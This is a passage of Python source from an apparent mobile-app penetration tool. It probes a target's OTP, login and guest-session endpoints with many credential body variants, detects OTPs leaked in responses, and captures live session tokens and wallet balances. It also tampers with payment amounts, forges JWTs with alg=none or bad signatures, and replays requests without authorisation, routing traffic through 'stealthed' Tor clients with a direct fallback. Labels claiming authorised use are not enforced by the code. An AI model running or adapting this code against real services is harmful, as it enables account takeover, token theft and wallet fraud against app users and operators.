        {"data": {"phone": digits, "country_code": cc}},
        {"data": {"mobile": e164, "area_code": area}},
        {"data": {"account": digits}},
    ]
    forms = [
        _form({"phone": digits}),
        _form({"mobile": e164, "country_code": cc}),
        _form({"phone": cc_digits, "area_code": area}),
    ]
    return _unique_payloads(flat + nested + forms)


def _login_bodies(phone: str, password: str, otp: str, mode: str) -> list[dict]:
    """Flat, country-code and nested credential variants for authorized login."""
    v = _phone_variants(phone)
    digits, e164, cc_digits = v["digits"], v["e164"], v["cc_digits"]
    cc, area = v["country_code"], v["area_code"]
    if mode == "otp":
        secret = (otp or "").strip()
        flat = [
            {"phone": digits, "otp": secret},
            {"mobile": digits, "otp": secret},
            {"phone": digits, "code": secret},
            {"mobile": digits, "verify_code": secret},
            {"account": digits, "otp": secret},
            {"phone": e164, "country_code": cc, "otp": secret},
            {"mobile": e164, "area_code": area, "code": secret},
            {"phone": cc_digits, "otp": secret, "area_code": area},
        ]
        nested = [
            {"data": {"phone": digits, "otp": secret}},
            {"data": {"mobile": e164, "code": secret}},
        ]
    else:
        secret = password or ""
        flat = [
            {"phone": digits, "password": secret},
            {"mobile": digits, "password": secret},
            {"account": digits, "password": secret},
            {"username": digits, "password": secret},
            {"mobile": digits, "passwd": secret},
            {"phone": e164, "country_code": cc, "password": secret},
            {"mobile": e164, "area_code": area, "password": secret},
            {"phone": cc_digits, "password": secret, "area_code": area},
        ]
        nested = [
            {"data": {"phone": digits, "password": secret}},
            {"data": {"mobile": e164, "password": secret}},
            {"data": {"account": digits, "password": secret}},
        ]
    if mode == "otp":
        forms = [
            _form({"phone": digits, "otp": secret}),
            _form({"mobile": digits, "code": secret}),
            _form({"phone": e164, "country_code": cc, "otp": secret}),
        ]
    else:
        forms = [
            _form({"phone": digits, "password": secret}),
            _form({"mobile": digits, "password": secret}),
            _form({"phone": e164, "country_code": cc, "password": secret}),
        ]
    return _unique_payloads(flat + nested + forms)


def _resolve_extracted_routes(
    target: str,
    extracted_routes,
    keywords: tuple[str, ...],
) -> list[str]:
    """Resolve APK/Web-recon routes against the target and prioritize auth routes."""
    origin = _origin(target)
    out: list[str] = []
    seen: set[str] = set()
    for raw in extracted_routes or []:
        if isinstance(raw, dict):
            raw = (
                raw.get("url")
                or raw.get("path")
                or raw.get("endpoint")
                or raw.get("route")
                or ""
            )
        route = str(raw or "").strip()
        if not route:
            continue
        if route.startswith(("http://", "https://")):
            url = normalize_url(route)
        elif origin:
            url = f"{origin}/{route.lstrip('/')}"
        else:
            continue
        low = url.lower()
        if not any(keyword in low for keyword in keywords):
            continue
        key = url.rstrip("/")
        if key in seen:
            continue
        seen.add(key)
        out.append(url)
    return out


def _route_urls_priority(
    target: str,
    default_paths: tuple[str, ...],
    extracted_routes,
    keywords: tuple[str, ...],
    explicit: str = "",
    limit: int = 9,
) -> list[str]:
    """Extracted auth routes first, explicit URL next, then the expanded defaults."""
    urls: list[str] = []
    if explicit.strip():
        urls.append(normalize_url(explicit.strip()))
    for url in _resolve_extracted_routes(target, extracted_routes, keywords):
        key = url.rstrip("/")
        if key not in {u.rstrip("/") for u in urls}:
            urls.append(url)
    for url in _endpoint_urls(target, default_paths):
        key = url.rstrip("/")
        if key not in {u.rstrip("/") for u in urls}:
            urls.append(url)
    return urls[:limit]


def _server_message(attempt: dict) -> str:
    body = attempt.get("json")
    if isinstance(body, dict):
        for key in ("message", "msg", "error", "detail", "error_message", "errmsg"):
            value = body.get(key)
            if value:
                return str(value)[:180]
        nested = body.get("data")
        if isinstance(nested, dict):
            for key in ("message", "msg", "error", "detail"):
                if nested.get(key):
                    return str(nested.get(key))[:180]
    return (attempt.get("text") or "")[:160]


def _route_diagnostics(attempts: list[dict]) -> dict:
    """Exact per-route HTTP status + server message for the in-app diagnostic box."""
    routes: list[dict] = []
    seen: set[str] = set()
    for attempt in attempts:
        url = attempt.get("url") or ""
        if not url or url in seen:
            continue
        seen.add(url)
        status = int(attempt.get("status") or 0)
        content_type = (attempt.get("content_type") or "").lower()
        is_html = bool(attempt.get("static_html")) or "text/html" in content_type
        if status == 0:
            category = "network_error"
        elif status == 404:
            category = "not_found"
        elif is_html and 200 <= status < 300:
            category = "static_html_200_filtered"
        elif is_html:
            category = "html_error_page"
        elif status in (400, 401, 403, 409, 422, 429):
            category = "rejected"
        elif 200 <= status < 300:
            category = "accepted"
        else:
            category = "other"
        routes.append(
            {
                "url": url,
                "http_status": status,
                "category": category,
                "server_message": _server_message(attempt),
                "error": attempt.get("error") or "",
            }
        )
    hints: list[str] = []
    blob = " ".join(
        f"{a.get('text') or ''} {json.dumps(a.get('json') or {}, default=str)}"
        for a in attempts
    ).lower()
    hint_map = (
        ("sign", "Request needs a native app signature header (sign/signature)."),
        ("x-sign", "Custom X-Sign header is required by the backend."),
        ("device_id", "A registered device_id is required; try Guest / Device Token mode."),
        ("deviceid", "A registered deviceId is required; try Guest / Device Token mode."),
        ("nonce", "A per-request nonce is enforced; capture a real signed request."),
        ("timestamp", "A timestamp-bound signature is enforced."),
        ("app_id", "An app_id / client_id header is required."),
        ("appid", "An appId header is required."),
        ("captcha", "A captcha token is enforced before OTP/login."),
        ("x-request-id", "A generated X-Request-Id header is enforced."),
    )
    for needle, hint in hint_map:
        if needle in blob and hint not in hints:
            hints.append(hint)
    if not hints and any(int(a.get("status") or 0) in (401, 403) for a in attempts):
        hints.append(
            "Server rejected the request with 401/403 — capture a genuine app request via Live App Traffic."
        )
    return {
        "probed_routes_summary": routes[:20],
        "signature_hints": hints[:6],
        "next_step_en": (
            "1-tap switch to Live App Traffic Capture and reuse the genuine signed app request."
            if hints
            else "Try Guest / Device Token mode or verify the authorized credentials."
        ),
        "next_step_hi": (
            "1-tap Live App Traffic Capture par switch karo aur genuine signed app request reuse karo."
            if hints
            else "Guest / Device Token mode try karo ya authorized credentials verify karo."
        ),
    }


def _guest_bodies(device_id: str, app_id: str = "", channel: str = "") -> list[dict]:
    meta = {"platform": "android", "app_version": _APP_CLIENT_VERSION}
    if app_id:
        meta["app_id"] = app_id
    if channel:
        meta["channel"] = channel
    base = {"device_id": device_id, **meta}
    return _unique_payloads(
        [
            base,
            {"device_id": device_id, "guest": True},
            {"uuid": device_id, "guest": True},
            {"data": base},
            {"data": {"uuid": device_id, "guest": True}},
            {"guest": True},
            # v6.1.0 - form-encoded guest/device initialization variants.
            _form({"device_id": device_id, "guest": "true"}),
            _form({**meta, "uuid": device_id}),
        ]
    )


def _looks_tor_blocked(result: dict) -> bool:
    """True when every route was blocked by a Tor/geo firewall, not by the API."""
    if not result:
        return False
    if result.get("login_success") or result.get("otp_leaked_in_response"):
        return False
    routes = result.get("probed_routes_summary") or []
    if not routes:
        return False
    statuses = [int(r.get("http_status") or 0) for r in routes]
    if all(status in (0, 403, 429, 503) for status in statuses):
        return True
    return all(
        (r.get("category") or "") == "static_html_200_filtered" for r in routes
    )


def _transport_block_summary(result: dict) -> dict:
    routes = result.get("probed_routes_summary") or []
    counts: dict[str, int] = {}
    for route in routes:
        key = str(int(route.get("http_status") or 0))
        counts[key] = counts.get(key, 0) + 1
    return {
        "routes_probed": len(routes),
        "status_counts": counts,
        "categories": sorted({str(r.get("category") or "") for r in routes}),
    }


def _mark_transport(result: dict, used: str, reason: str = "") -> dict:
    result["transport_used"] = used
    result["transport_fallback_available"] = used != "direct-sms-fallback"
    if reason:
        result["transport_fallback_reason"] = reason
    return result


def _tor_block_reason(result: dict) -> str:
    summary = _transport_block_summary(result)
    codes = ", ".join(
        f"{code}×{count}" for code, count in sorted(summary["status_counts"].items())
    )
    return (
        "Onion/Tor exit was blocked by the target or geo-fenced SMS gateway "
        f"({codes or 'no HTTP response'}); a safe direct-transport retry was used "
        "for this authorised test."
    )


def _enrich_auth_result(result: dict, mode: str) -> dict:
    """Attach v5.9.0 auth-readiness, playbook, timeline and hint library."""
    try:
        readiness = build_auth_readiness(result, mode)
        result["auth_readiness"] = readiness
        result["auth_playbook"] = build_auth_playbook(readiness)
        result["auth_timeline"] = build_auth_timeline(result)
        result["signature_header_library"] = build_signature_hint_library()
        if mode == "guest":
            result["device_templates"] = build_device_templates()
    except Exception:
        result.setdefault("auth_readiness", {"verdict": "UNKNOWN", "readiness_score": 0})
    return result


async def _send_otp_core(
    client: httpx.AsyncClient,
    target: str,
    phone: str,
    auth_token: str = "",
    sem: asyncio.Semaphore | None = None,
    extracted_routes: list[str] | None = None,
    device_id: str = "",
    app_id: str = "",
    channel: str = "",
) -> dict:
    sem = sem or asyncio.Semaphore(4)
    digits = _digits(phone)
    bodies = _otp_bodies(phone)
    headers = _base_headers(
        auth_token,
        authorized=True,
        device_id=device_id,
        app_id=app_id,
        channel=channel,
    )
    urls = _route_urls_priority(
        target,
        SMS_OTP_PATHS,
        extracted_routes,
        AUTH_ROUTE_KEYWORDS,
        limit=9,
    )

    async def probe_path(url: str) -> list[dict]:
        attempts = []
        for body in bodies[:12]:
            attempt = await _post_attempt(client, url, body, headers, sem)
            attempts.append(attempt)
            status = int(attempt.get("status") or 0)
            # Route missing / unreachable: other body variants cannot change that.
            if status in (0, 404, 405):
                break
            # Keep trying format variants until a clean 2xx JSON response.
            if _ok_attempt(attempt):
                break
        return attempts

    groups = await asyncio.gather(*(probe_path(url) for url in urls))
    attempts = [attempt for group in groups for attempt in group]
    preferred = next((a for a in attempts if _ok_attempt(a)), None)
    preferred = preferred or next((a for a in attempts if _json_like_attempt(a)), None)
    leak = _otp_leak_payload(preferred) if preferred else None
    leak_field = leak[0] if leak else ""
    leak_value = leak[1] if leak else ""
    diagnostics = _route_diagnostics(attempts)
    raw_body = (preferred or {}).get("request_body") or {"phone": digits}
    return _enrich_auth_result({
        "ok": True,
        "target_url": target,
        "phone_masked": _mask_phone(phone),
        "endpoint_used": (preferred or {}).get("url") or "",
        "http_status": (preferred or {}).get("status") or 0,
        "json_response": (preferred or {}).get("json"),
        "raw_response_json": (preferred or {}).get("text") or "",
        "otp_leaked_in_response": bool(leak),
        "leaked_otp_field": leak_field,
        "leaked_otp_value": leak_value,
        "probed_count": len(attempts),
        "probes": [_attempt_summary(item) for item in attempts[:16]],
        "probed_routes_summary": diagnostics["probed_routes_summary"],
        "signature_hints": diagnostics["signature_hints"],
        "next_step_en": diagnostics["next_step_en"],
        "next_step_hi": diagnostics["next_step_hi"],
        "diagnostics": diagnostics,
        "headers_synthesized": _synthesized_header_names(headers),
        "request_encodings_tested": sorted(
            {str(a.get("request_encoding") or "json") for a in attempts}
        ),
        "transport_used": "onion",
        "phone_variants_tested": [
            "digits", "e164", "country_code", "area_code", "nested_data",
        ],
        "extracted_routes_used": _resolve_extracted_routes(
            target, extracted_routes, AUTH_ROUTE_KEYWORDS
        )[:12],
        "static_html_filtered": sum(1 for item in attempts if item.get("static_html")),
        "raw_request_curl": _curl_request(
            "POST",
            (preferred or {}).get("url") or urls[0],
            headers,
            raw_body,
        ),
        "explanation_en": (
            "OTP is exposed in the JSON response; an attacker can read it and complete login."
            if leak
            else "OTP was not found in the live JSON response body."
        ),
        "explanation_hi": (
            "OTP JSON response me expose hua; attacker use padh kar login complete kar sakta hai."
            if leak
            else "Live JSON response body me OTP nahi mila."
        ),
        "safety": {
            "authorized_test_account_required": True,
            "raw_token_stored": False,
            "static_html_200_rejected": True,
        },
    }, "otp_send")


async def direct_api_send_otp(
    target_url: str,
    phone: str,
    auth_token: str = "",
    extracted_routes: list[str] | None = None,
    device_id: str = "",
    app_id: str = "",
    channel: str = "",
) -> dict:
    target = _assert_public(target_url, "target_url")
    if len(_digits(phone)) < 6:
        raise ValueError("A valid authorized test phone number is required")
    timeout = httpx.Timeout(14.0, connect=6.0)
    core_args = dict(
        phone=phone,
        auth_token=_clean_token(auth_token),
        extracted_routes=extracted_routes,
        device_id=device_id,
        app_id=app_id,
        channel=channel,
    )
    async with create_stealthed_async_client(
        timeout=timeout, follow_redirects=False
    ) as client:
        result = await _send_otp_core(client, target, **core_args)
    _mark_transport(result, "onion")
    # v6.1.0 - geo-fenced SMS gateways often block Tor exits. Retry once over a
    # hardened direct transport so the authorised OTP SMS can still be delivered.
    if _looks_tor_blocked(result):
        reason = _tor_block_reason(result)
        onion_summary = _transport_block_summary(result)
        note_sms_direct_fallback()
        async with create_stealthed_async_client(
            use_onion=False, timeout=timeout, follow_redirects=False
        ) as direct_client:
            direct_result = await _send_otp_core(direct_client, target, **core_args)
        _mark_transport(direct_result, "direct-sms-fallback", reason)
        direct_result["onion_attempt_summary"] = onion_summary
        return direct_result
    return result


async def _login_probe_core(
    client: httpx.AsyncClient,
    target: str,
    phone: str,
    *,
    password: str = "",
    otp: str = "",
    mode: str = "password",
    login_url: str = "",
    sem: asyncio.Semaphore | None = None,
    extracted_routes: list[str] | None = None,
    device_id: str = "",
    app_id: str = "",
    channel: str = "",
) -> dict:
    sem = sem or asyncio.Semaphore(4)
    headers = _base_headers(
        "",
        authorized=True,
        device_id=device_id,
        app_id=app_id,
        channel=channel,
    )
    urls = _route_urls_priority(
        target,
        LOGIN_PATHS,
        extracted_routes,
        AUTH_ROUTE_KEYWORDS,
        explicit=login_url,
        limit=10,
    )

    if mode == "otp":
        if not (otp or "").strip():
            raise ValueError("OTP is required for 2-step OTP login")
    else:
        if not (password or "").strip():
            raise ValueError("Password is required for password login")
    bodies = _login_bodies(phone, password, otp, mode)

    async def probe_path(url: str) -> list[dict]:
        attempts = []
        for body in bodies[:14]:
            attempt = await _post_attempt(client, url, body, headers, sem)
            attempts.append(attempt)
            status = int(attempt.get("status") or 0)
            if status in (0, 404, 405):
                break
            if _json_like_attempt(attempt):
                token, _source = _token_from_response(
                    _response_from_attempt(attempt),
                    attempt.get("json"),
                )
                if token or _success_markers(attempt.get("json")):
                    break
        return attempts

    groups = await asyncio.gather(*(probe_path(url) for url in urls))
    attempts = [attempt for group in groups for attempt in group]
    winner = None
    winner_token = ""
    winner_source = "none"
    for attempt in sorted(attempts, key=lambda a: 0 if _ok_attempt(a) else 1):
        if not _json_like_attempt(attempt):
            continue
        token, source = _token_from_response(
            _response_from_attempt(attempt),
            attempt.get("json"),
        )
        if token:
            winner, winner_token, winner_source = attempt, token, source
            break
        if _ok_attempt(attempt) and _success_markers(attempt.get("json")) and winner is None:
            winner = attempt
    if winner is None:
        winner = next((a for a in attempts if _ok_attempt(a)), None)
        winner = winner or next((a for a in attempts if _json_like_attempt(a)), None)
    diagnostics = _route_diagnostics(attempts)
    raw_body = (winner or {}).get("request_body") or (bodies[0] if bodies else {})
    return _enrich_auth_result({
        "ok": True,
        "target_url": target,
        "login_mode": mode,
        "phone_masked": _mask_phone(phone),
        "endpoint_used": (winner or {}).get("url") or "",
        "http_status": (winner or {}).get("status") or 0,
        "login_success": bool(winner_token),
        "auth_token": winner_token,
        "auth_token_masked": mask_token(winner_token),
        "token_source": winner_source,
        "json_response": (winner or {}).get("json"),
        "raw_response_json": (winner or {}).get("text") or "",
        "probed_count": len(attempts),
        "probes": [_attempt_summary(item) for item in attempts[:16]],
        "probed_routes_summary": diagnostics["probed_routes_summary"],
        "signature_hints": diagnostics["signature_hints"],
        "next_step_en": diagnostics["next_step_en"],
        "next_step_hi": diagnostics["next_step_hi"],
        "diagnostics": diagnostics,
        "headers_synthesized": _synthesized_header_names(headers),
        "request_encodings_tested": sorted(
            {str(a.get("request_encoding") or "json") for a in attempts}
        ),
        "transport_used": "onion",
        "phone_variants_tested": [
            "digits", "e164", "country_code", "area_code", "nested_data",
        ],
        "extracted_routes_used": _resolve_extracted_routes(
            target, extracted_routes, AUTH_ROUTE_KEYWORDS
        )[:12],
        "static_html_filtered": sum(1 for item in attempts if item.get("static_html")),
        "raw_request_curl": _curl_request(
            "POST",
            (winner or {}).get("url") or urls[0],
            headers,
            raw_body,
        ),
        "safety": {
            "authorized_test_account_required": True,
            "raw_token_stored": False,
            "static_html_200_rejected": True,
        },
    }, "login")


def _default_device_id() -> str:
    return f"kavach-test-{int(time.time() * 1000)}"


async def _guest_login_core(
    client: httpx.AsyncClient,
    target: str,
    device_id: str = "",
    auth_token: str = "",
    sem: asyncio.Semaphore | None = None,
    extracted_routes: list[str] | None = None,
    app_id: str = "",
    channel: str = "",
) -> dict:
    """Guest / device-initialization session discovery (no SMS required)."""
    sem = sem or asyncio.Semaphore(4)
    device = (device_id or "").strip() or _default_device_id()
    headers = _base_headers(
        auth_token,
        authorized=True,
        device_id=device,
        app_id=app_id,
        channel=channel,
    )
    urls = _route_urls_priority(
        target,
        GUEST_PATHS,
        extracted_routes,
        GUEST_ROUTE_KEYWORDS,
        limit=9,
    )
    bodies = _guest_bodies(device, app_id=app_id, channel=channel)

    async def probe_path(url: str) -> list[dict]:
        attempts = []
        for body in bodies:
            attempt = await _post_attempt(client, url, body, headers, sem)
            attempts.append(attempt)
            if int(attempt.get("status") or 0) in (0, 404, 405):
                break
            if not _json_like_attempt(attempt):
                continue
            token, _source = _token_from_response(
                _response_from_attempt(attempt),
                attempt.get("json"),
            )
            if token:
                break
        return attempts

    groups = await asyncio.gather(*(probe_path(url) for url in urls))
    attempts = [attempt for group in groups for attempt in group]
    winner = None
    winner_token = ""
    winner_source = "none"
    for attempt in sorted(attempts, key=lambda a: 0 if _ok_attempt(a) else 1):
        if not _json_like_attempt(attempt):
            continue
        token, source = _token_from_response(
            _response_from_attempt(attempt),
            attempt.get("json"),
        )
        if token:
            winner, winner_token, winner_source = attempt, token, source
            break
    diagnostics = _route_diagnostics(attempts)
    raw_body = (winner or {}).get("request_body") or (bodies[0] if bodies else {})
    return _enrich_auth_result({
        "ok": True,
        "target_url": target,
        "login_mode": "guest",
        "phone_masked": "***",
        "device_id_masked": mask_token(device),
        "endpoint_used": (winner or {}).get("url") or "",
        "http_status": (winner or {}).get("status") or 0,
        "login_success": bool(winner_token),
        "auth_token": winner_token,
        "auth_token_masked": mask_token(winner_token),
        "token_source": winner_source,
        "json_response": (winner or {}).get("json"),
        "raw_response_json": (winner or {}).get("text") or "",
        "probed_count": len(attempts),
        "probes": [_attempt_summary(item) for item in attempts[:16]],
        "probed_routes_summary": diagnostics["probed_routes_summary"],
        "signature_hints": diagnostics["signature_hints"],
        "next_step_en": diagnostics["next_step_en"],
        "next_step_hi": diagnostics["next_step_hi"],
        "diagnostics": diagnostics,
        "headers_synthesized": _synthesized_header_names(headers),
        "request_encodings_tested": sorted(
            {str(a.get("request_encoding") or "json") for a in attempts}
        ),
        "transport_used": "onion",
        "guest_routes_tested": len(urls),
        "device_id_used": device,
        "extracted_routes_used": _resolve_extracted_routes(
            target, extracted_routes, GUEST_ROUTE_KEYWORDS
        )[:12],
        "static_html_filtered": sum(1 for item in attempts if item.get("static_html")),
        "raw_request_curl": _curl_request(
            "POST",
            (winner or {}).get("url") or urls[0],
            headers,
            raw_body,
        ),
        "safety": {
            "authorized_test_account_required": True,
            "raw_token_stored": False,
            "static_html_200_rejected": True,
        },
    }, "guest")


async def _fetch_balance_any(
    client: httpx.AsyncClient,
    target: str,
    balance_check_url: str,
    token: str,
) -> dict:
    attempts: list[dict] = []
    urls = []
    if balance_check_url.strip():
        urls.append(normalize_url(balance_check_url.strip()))
    urls.extend(_endpoint_urls(target, PROFILE_PATHS))
    seen: set[str] = set()
    for url in urls:
        if not url or url.rstrip("/") in seen:
            continue
        seen.add(url.rstrip("/"))
        try:
            resp = await client.get(url, headers=_base_headers(token, authorized=bool(token)))
        except Exception as exc:
            attempts.append({"url": url, "status": 0, "error": type(exc).__name__})
            continue
        static_html = _is_static_html_without_mutation(resp)
        balance = None
        if not static_html:
            try:
                balance = _extract_balance(resp.json())
            except Exception:
                balance = None
            if balance is None:
                balance = _regex_balance(resp.text or "")
        attempts.append(
            {
                "url": url,
                "status": resp.status_code,
                "balance_found": balance is not None,
                "static_html": static_html,
            }
        )
        if balance is not None:
            return {
                "ok": True,
                "url": url,
                "status": resp.status_code,
                "balance": balance,
                "attempts": attempts,
            }
    return {"ok": False, "url": "", "status": 0, "balance": None, "attempts": attempts}


async def direct_api_login(
    target_url: str,
    phone: str,
    password: str = "",
    otp: str = "",
    mode: str = "password",
    login_url: str = "",
    balance_check_url: str = "",
    auth_token: str = "",
    device_id: str = "",
    extracted_routes: list[str] | None = None,
    app_id: str = "",
    channel: str = "",
) -> dict:
    target = _assert_public(target_url, "target_url")
    if login_url.strip():
        _assert_public(login_url, "login_url")
    if balance_check_url.strip():
        _assert_public(balance_check_url, "balance_check_url")
    if mode not in ("password", "otp", "guest"):
        mode = "otp" if otp else "password"
    if mode != "guest" and len(_digits(phone)) < 6:
        raise ValueError("A valid authorized test phone number is required")
    timeout = httpx.Timeout(18.0, connect=6.0)
    clean_token = _clean_token(auth_token)

    async def _run(client: httpx.AsyncClient):
        if mode == "guest":
            login_result = await _guest_login_core(
                client,
                target,
                device_id=device_id or _default_device_id(),
                auth_token=clean_token,
                extracted_routes=extracted_routes,
                app_id=app_id,
                channel=channel,
            )
        else:
            login_result = await _login_probe_core(
                client,
                target,
                phone,
                password=password,
                otp=otp,
                mode=mode,
                login_url=login_url,
                extracted_routes=extracted_routes,
                device_id=device_id,
                app_id=app_id,
                channel=channel,
            )
        token_value = login_result.get("auth_token") or clean_token
        balance_result = await _fetch_balance_any(
            client, target, balance_check_url, token_value
        )
        return login_result, balance_result, token_value

    async with create_stealthed_async_client(
        timeout=timeout, follow_redirects=False
    ) as client:
        login, balance, token = await _run(client)
    _mark_transport(login, "onion")
    # v6.1.0 - one-time hardened direct retry when Tor exits are geo-blocked.
    if _looks_tor_blocked(login):
        reason = _tor_block_reason(login)
        onion_summary = _transport_block_summary(login)
        note_sms_direct_fallback()
        async with create_stealthed_async_client(
            use_onion=False, timeout=timeout, follow_redirects=False
        ) as direct_client:
            login, balance, token = await _run(direct_client)
        _mark_transport(login, "direct-sms-fallback", reason)
        login["onion_attempt_summary"] = onion_summary
    origin = _origin(target)
    endpoints = [url for url in (login.get("endpoint_used"), balance.get("url")) if url]
    try:
        auto_fill = await build_auto_fill_tamper_config(
            urls=endpoints + [target],
            text="",
            endpoints=endpoints,
            origins=[origin] if origin else [],
            run_precheck=False,
            token=token,
        )
    except Exception:
        auto_fill = {
            "primary_origin": origin,
            "suggested_transaction_url": target,
            "suggested_balance_url": balance.get("url") or "",
            "auto_filled_tamper_ready": bool(target),
            "badge": "⚡ Auto-Fill Ready" if target else "No tamper target found",
        }
    if login.get("login_success"):
        if mode == "guest":
            explanation_en = (
                "Guest/device initialization returned a live session token; "
                "the token and wallet balance were auto-filled."
            )
            explanation_hi = (
                "Guest/device initialization se live session token mila; "
                "token aur wallet balance auto-fill ho gaye."
            )
        else:
            explanation_en = (
                "Login succeeded and the live session token + wallet balance were captured."
            )
            explanation_hi = (
                "Login successful hua aur live session token + wallet balance capture ho gaya."
            )
    else:
        explanation_en = (
            "No login token was returned by the probed JSON endpoints; "
            "check the diagnostic route list, try Guest/Device mode, or capture a genuine app request."
        )
        explanation_hi = (
            "Probed JSON endpoints se login token nahi mila; diagnostic route list dekho, "
            "Guest/Device mode try karo ya genuine app request capture karo."
        )
    return {
        **login,
        "before_balance": balance.get("balance"),
        "balance_url": balance.get("url") or "",
        "balance_http_status": balance.get("status") or 0,
        "balance_attempts": balance.get("attempts") or [],
        "auto_fill_tamper_config": auto_fill,
        "explanation_en": explanation_en,
        "explanation_hi": explanation_hi,
    }


async def direct_api_guest_login(
    target_url: str,
    device_id: str = "",
    auth_token: str = "",
    balance_check_url: str = "",
    extracted_routes: list[str] | None = None,
    app_id: str = "",
    channel: str = "",
) -> dict:
    """Guest/device session fallback for backends that skip SMS delivery."""
    return await direct_api_login(
        target_url=target_url,
        phone="",
        mode="guest",
        device_id=device_id,
        auth_token=auth_token,
        balance_check_url=balance_check_url,
        extracted_routes=extracted_routes,
        app_id=app_id,
        channel=channel,
    )


# ---------------------------------------------------------------------------
# Individual practical checks
# ---------------------------------------------------------------------------
def _tamper_payload(sample_payload, original: float, tampered: float) -> tuple[dict, int]:
    payload = copy.deepcopy(sample_payload) if isinstance(sample_payload, dict) and sample_payload else {}
    if not payload:
        payload = {"amount": original}
    changed = _replace_money_fields(payload, float(original), float(tampered))
    if changed == 0:
        key = _detect_amount_key(json.dumps(payload, ensure_ascii=False)) or "amount"
        payload[key] = int(tampered) if float(tampered).is_integer() else tampered
        changed = 1
    return payload, changed


async def _wallet_check(
    client: httpx.AsyncClient,
    target: str,
    balance_url: str,
    token: str,
    original: float,
    tampered: float,
    sample_payload: dict | None,
    method: str,
) -> dict:
    method = (method or "POST").upper()
    if method not in ("POST", "PUT", "PATCH"):
        method = "POST"
    payload, changed = _tamper_payload(sample_payload, original, tampered)
    headers = _base_headers(token, authorized=True)
    before_result, before_attempts = await _read_balance(client, target, balance_url, token)
    before = before_result.get("balance")
    status = 0
    body_text = ""
    static_html = False
    confirms = False
    error = ""
    try:
        resp = await client.request(method, target, headers=headers, json=payload)
        status = int(resp.status_code or 0)
        body_text = _redact_text(resp.text)
        static_html = _is_static_html_without_mutation(resp)
        confirms = False if static_html else _confirms_tampered_amount(resp, tampered)
        json_body = None if static_html else _body_json(resp)
    except Exception as exc:
        json_body = None
        error = type(exc).__name__
    after_result, _ = await _read_balance(
        client, target, balance_url or before_result.get("url") or "", token
    )
    after = after_result.get("balance")
    diff = after - before if isinstance(before, (int, float)) and isinstance(after, (int, float)) else None
    vulnerable = False
    if diff is not None:
        vulnerable = diff >= max(1.0, (tampered - original) * 0.5)
    if not vulnerable and 200 <= status < 300 and not static_html and confirms:
        vulnerable = _success_markers(json_body) or (diff is None or diff > 0)
    if static_html:
        vulnerable = False
    return _check_result(
        "wallet_amount_tamper",
        vulnerable=vulnerable,
        http_status=status,
        endpoint=target,
        method=method,
        before_balance=before,
        after_balance=after,
        diff_balance=diff,
        raw_request_curl=_curl_request(method, target, headers, payload),
        raw_response_json=body_text,
        extra={
            "payload_sent": payload,
            "amount_fields_changed": changed,
            "confirms_tampered_amount": confirms,
            "static_html_endpoint": static_html,
            "main_error": error,
            "balance_url": before_result.get("url") or "",
            "balance_probe_attempts": before_attempts[:8],
        },
    )


async def _jwt_check(
    client: httpx.AsyncClient,
    target: str,
    balance_url: str,
    token: str,
    method: str,
) -> dict:
    token = _clean_token(token)
    if not token or token.count(".") != 2:
        return _check_result(
            "jwt_alg_none_tamper",
            vulnerable=False,
            endpoint=balance_url or target,
            method="GET",
            extra={
                "applicable": False,
                "skipped": True,
                "reason": "Provided token is not a JWT (no header.payload.signature shape)",
            },
        )
    urls = []
    if balance_url.strip():
        urls.append(normalize_url(balance_url.strip()))
    urls.extend(_endpoint_urls(target, PROFILE_PATHS))
    profile_url = ""
    baseline_status = 0
    baseline_json = None
    for url in urls:
        try:
            resp = await client.get(url, headers=_base_headers(token, authorized=True))
        except Exception:
            continue
        if _is_static_html_without_mutation(resp):
            continue
        try:
            data = resp.json()
        except Exception:
            data = None
        if 200 <= resp.status_code < 300 and data is not None:
            profile_url, baseline_status, baseline_json = url, resp.status_code, data
            break
    if not profile_url:
        profile_url = urls[0] if urls else target
    probes = {}
    for label, forged in (
        ("alg_none", _craft_alg_none(token)),
        ("bad_signature", _craft_bad_signature(token)),
    ):
        if not forged:
            continue
        try:
            resp = await client.get(profile_url, headers=_base_headers(forged, authorized=True))
            static_html = _is_static_html_without_mutation(resp)
            try:
                data = None if static_html else resp.json()
            except Exception:
                data = None
            accepted = (
                200 <= resp.status_code < 300
                and data is not None
                and not static_html
                and _has_sensitive_payload(data)
            )
            probes[label] = {
                "status": resp.status_code,
                "accepted": accepted,
                "body_preview": _redact_text(resp.text, 300),
                "raw_request_curl": _curl_request(
                    "GET", profile_url, _base_headers(forged, authorized=True), None
                ),
            }
        except Exception as exc:
            probes[label] = {"status": 0, "accepted": False, "error": type(exc).__name__}
    alg = probes.get("alg_none") or {}
    bad = probes.get("bad_signature") or {}
    vulnerable = bool(alg.get("accepted") or bad.get("accepted"))
    return _check_result(
        "jwt_alg_none_tamper",
        vulnerable=vulnerable,
        http_status=(alg.get("status") or bad.get("status") or 0),
        endpoint=profile_url,
        method="GET",
        raw_request_curl=(alg.get("raw_request_curl") or bad.get("raw_request_curl") or ""),
        raw_response_json=(alg.get("body_preview") or bad.get("body_preview") or ""),
        extra={
            "applicable": True,
            "baseline_status": baseline_status,
            "baseline_json_like": baseline_json is not None,
            "alg_none": alg,
            "bad_signature": bad,
            "token_masked": mask_token(token),
        },
    )


async def _unauth_check(
    client: httpx.AsyncClient,
    target: str,
    balance_url: str,
    token: str,
    original: float,
    sample_payload: dict | None,
    method: str,
) -> dict:
    method = (method or "POST").upper()
    if method not in ("POST", "PUT", "PATCH"):
        method = "POST"
    payload, _ = _tamper_payload(sample_payload, original, original)
    unauth_headers = {
        "User-Agent": "KavachScan-Authorized-Practical-Lab/5.5.0",
        "Accept": "application/json, text/plain, */*",
        "Content-Type": "application/json",
        "X-Kavach-Authorized-Test": "true",
    }
    unauth_status = 0
    unauth_accepted = False
    unauth_body = ""
    try:
        resp = await client.request(method, target, headers=unauth_headers, json=payload)
        unauth_status = resp.status_code
        static_html = _is_static_html_without_mutation(resp)
        try:
            data = None if static_html else resp.json()
        except Exception:
            data = None
        unauth_body = _redact_text(resp.text, 300)
        unauth_accepted = (
            200 <= unauth_status < 300
            and data is not None
            and not static_html
            and (_success_markers(data) or _has_sensitive_payload(data))
        )
    except Exception:
        pass

    before_result, _ = await _read_balance(client, target, balance_url, token)
    before = before_result.get("balance")
    first_status = 0
    second_status = 0
    first_body = ""
    second_body = ""
    guard_present = False
    both_success = False
    second_ok = False
    if token:
        auth_headers = _base_headers(token, authorized=True)
        try:
            first = await client.request(method, target, headers=auth_headers, json=payload)
            first_status = first.status_code
            first_body = _redact_text(first.text, 240)
        except Exception:
            first_status = 0
        try:
            second = await client.request(
